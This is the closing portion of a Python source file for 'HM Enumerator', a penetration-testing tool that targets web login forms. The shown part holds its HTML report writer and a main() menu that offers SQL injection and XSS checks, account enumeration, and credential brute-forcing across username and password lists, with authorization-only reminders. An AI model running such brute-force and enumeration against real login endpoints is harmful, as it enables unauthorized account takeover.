            else:
                html.append('  <p>No vulnerabilities detected — no remediation required.</p>')

            # Link to log
            log_files = []
            for handler in getattr(self.logger, 'handlers', []):
                if isinstance(handler, logging.FileHandler):
                    log_files.append(handler.baseFilename)
            if log_files:
                html.append('  <h2>Logs</h2>')
                for lf in log_files:
                    html.append(f'  <p>Log file: {escape(lf)}</p>')

            html.append('  <hr>')
            html.append('  <p>Report generated by HM Enumerator v2.2 (Enhanced)</p>')
            html.append('<H5><center>Tested By : Hisham Al-Hamdi</center></H5>')
            html.append('</body>')
            html.append('</html>')

            with open(report_file, 'w', encoding='utf-8') as f:
                f.write('\n'.join(html))

            self.logger.info(f'Report generated: {report_file}')
            self.print_status(f'Report saved to: {report_file}', 'success')

        except Exception as e:
            self.print_status(f"Failed to generate HTML report: {e}", 'error')


def main():
    if len(sys.argv) != 3:
        # Update usage message for clarity as files are now user-prompted, but password file is required
        print(f"{Colors.BOLD}--------------------------------------------------------------")
        print(f"{Colors.RED}{Colors.BOLD}Usage:{Colors.ENDC} {Colors.BOLD}python3 HMEN.py <email_or_username_list> <password_list>")
        print(f"{Colors.RED}{Colors.BOLD}Example:{Colors.ENDC} {Colors.BOLD}python3 HMEN.py accounts.txt passwords.txt")
        print(f"--------------------------------------------------------------")
        print(f"""{Colors.YELLOW}{Colors.BOLD}HM Enumerator v2.2 (Enhanced) — authorized security testing only {Colors.ENDC}
{Colors.RED}{Colors.BOLD}Features:{Colors.ENDC}
  • Vulnerability scanning: basic SQL injection & XSS checks plus username/email enumeration detection.
  • Account enumeration: probes login endpoints to find valid usernames/emails.
  • Brute-force modes:
      - Scan & Enumerate: run scans, find valid accounts, then optionally brute-force those accounts.
      - Brute Force (All combos): attempt every account × password from provided lists.
  • Outputs: colorized terminal output, rotating file logs, and a developer-friendly HTML report with remediation guidance.
  • Safety: respects a max thread limit, optional CSRF detection, and marks targets ending in .php as likely to leak enumeration details.

{Colors.RED}{Colors.BOLD}Usage arguments:{Colors.ENDC}
  The first argument contains the email/username list (e.g., user_list.txt).
  The second argument contains the password list (e.g., password_list.txt).
  
{Colors.YELLOW}{Colors.BOLD}[*]Only run against systems you own or have explicit authorization to test {Colors.ENDC}""")
        sys.exit(1)

    # Arguments
    account_list_file = sys.argv[1]
    password_list_file = sys.argv[2]
    
    print(BANNER)
    print(f"{Colors.CYAN}[*]{Colors.PURPLE} HM Enumerator v2.2 {Colors.ENDC} | {Colors.YELLOW}For authorized security testing and penetration testing only{Colors.ENDC}\n")
    print(f"{Colors.CYAN}[*]{Colors.ENDC} Generated By: {Colors.BLUE}Hisham Al-Hamdi{Colors.ENDC} | {Colors.BLUE}2025{Colors.ENDC} \n")
    print(f"{Colors.YELLOW}Authorization reminder:{Colors.ENDC} Only run this tool against systems you own or have explicit permission to test.\n")

    target_url = input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter target URL (e.g., http://example.com/login.php): ").strip()
    if not target_url:
        print(f"{Colors.RED}[!]{Colors.ENDC} Error: Target URL cannot be empty")
        sys.exit(1)

    try:
        threads = int(input(f"{Colors.YELLOW}[?]{Colors.ENDC} Enter number of threads (default 10): ") or 10)
    except ValueError:
        threads = 10

    # Field Detection Prompts
    print(f"\n{Colors.YELLOW}[?]{Colors.ENDC} You can provide the form field names for the input fields.")
    print(f"{Colors.YELLOW}[?]{Colors.ENDC} If you press Enter the script will try to auto-detect them from the login form.")
    username_field_name = input(f"{Colors.YELLOW}Username/email field name (e.g., useremail or username): {Colors.ENDC}").strip() or None
    password_field_name = input(f"{Colors.YELLOW}Password field name (e.g., userpassword or password): {Colors.ENDC}").strip() or None

    # Optionally allow custom log/report directories
    log_dir = input(f"{Colors.YELLOW}Log directory (default 'logs'): {Colors.ENDC}").strip() or 'logs'
    report_dir = input(f"{Colors.YELLOW}Report directory (default 'reports'): {Colors.ENDC}").strip() or 'reports'


    # Menu selection: Scan & Enumerate or Brute Force all combos
    print(f"\n{Colors.RED}{Colors.BOLD}[*]Choose an operation mode:{Colors.ENDC}")
    print(f"{Colors.BOLD}  1) Scan & Enumerate (vulnerability scan + account enumeration + brute-force on valid accounts)")
    print(f"{Colors.BOLD}  2) Brute Force (attempt all account × password combinations from provided lists)")
    choice = input(f"{Colors.YELLOW}Select 1 or 2 (default 1): {Colors.ENDC}").strip() or "1"
    if choice not in ('1', '2'):
        print(f"{Colors.RED}Invalid selection. Exiting.{Colors.ENDC}")
        sys.exit(1)

    # Determine which account file is which (crude way, but works for the current arg structure)
    # Assume the single provided account list contains *all* accounts (emails OR usernames), 
    # but for mode 1, we let the user specify if they want to separate them.
    # We will use the main argument for the primary account list (emails in the original code).
    email_file_for_mode1 = None
    username_file_for_mode1 = None

    if choice == '1':
        print(f"\n{Colors.YELLOW}[!]{Colors.ENDC} You provided one account list: {account_list_file}")
        # Ask the user if this file contains usernames, emails, or both, and how to proceed
        
        print(f"\n{Colors.RED}{Colors.BOLD}[*]Account list type for enumeration (Mode 1):{Colors.ENDC}")
        print(f"{Colors.BOLD}  1) The file '{account_list_file}' contains emails.")
        print(f"{Colors.BOLD}  2) The file '{account_list_file}' contains usernames.")
        print(f"{Colors.BOLD}  3) The file '{account_list_file}' contains both (will be treated as mixed list for simplicity).")
        print(f"{Colors.BOLD}  4) Split into specific lists (Username/Email - recommended for best results).")
        account_type_choice = input(f"{Colors.YELLOW}Select 1, 2, 3, or 4 (default 3): {Colors.ENDC}").strip() or "3"

        if account_type_choice == '1':
            email_file_for_mode1 = account_list_file
        elif account_type_choice == '2':
            username_file_for_mode1 = account_list_file
        elif account_type_choice == '3':
            # Use the single file name for both checks, relying on @ to try to distinguish in the check functions
            email_file_for_mode1 = account_list_file
            username_file_for_mode1 = account_list_file
        elif account_type_choice == '4':
             username_file_for_mode1 = input(f"{Colors.YELLOW}Enter the Username list file path (press Enter to skip): {Colors.ENDC}").strip() or None
             email_file_for_mode1 = input(f"{Colors.YELLOW}Enter the Email list file path (press Enter to skip): {Colors.ENDC}").strip() or None
        else:
            print(f"{Colors.RED}Invalid account type selection. Exiting.{Colors.ENDC}")
            sys.exit(1)

    enumerator = HMEnumerator(
        target_url,
        max_threads=threads,
        suppress_csrf_warning=True,
        username_field_name=username_field_name,
        password_field_name=password_field_name,
        log_dir=log_dir,
        report_dir=report_dir
    )

    if choice == '1':
        # Mode 1: Scan, Enumerate, Brute-force Valid
        # Pass the separate (potentially same) lists for username and email enumeration
        enumerator.enumerate_credentials(
            email_file=email_file_for_mode1, 
            password_file=password_list_file,
            username_file=username_file_for_mode1
        )
    else:
        # Mode 2: Brute-force all combos
        # Pass the single account list as both *potentially*, which means all lines will be tested
        # against all passwords. Since this is an unguided brute-force, one list is simpler.
        enumerator.brute_force_all(
            password_file=password_list_file,
            email_file=account_list_file, # Use the argument file as the all-in-one account list
            username_file=None # Pass None for the second one to keep logic clean, all are in email_file for this mode
        )


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nExiting Program...")
        exit()
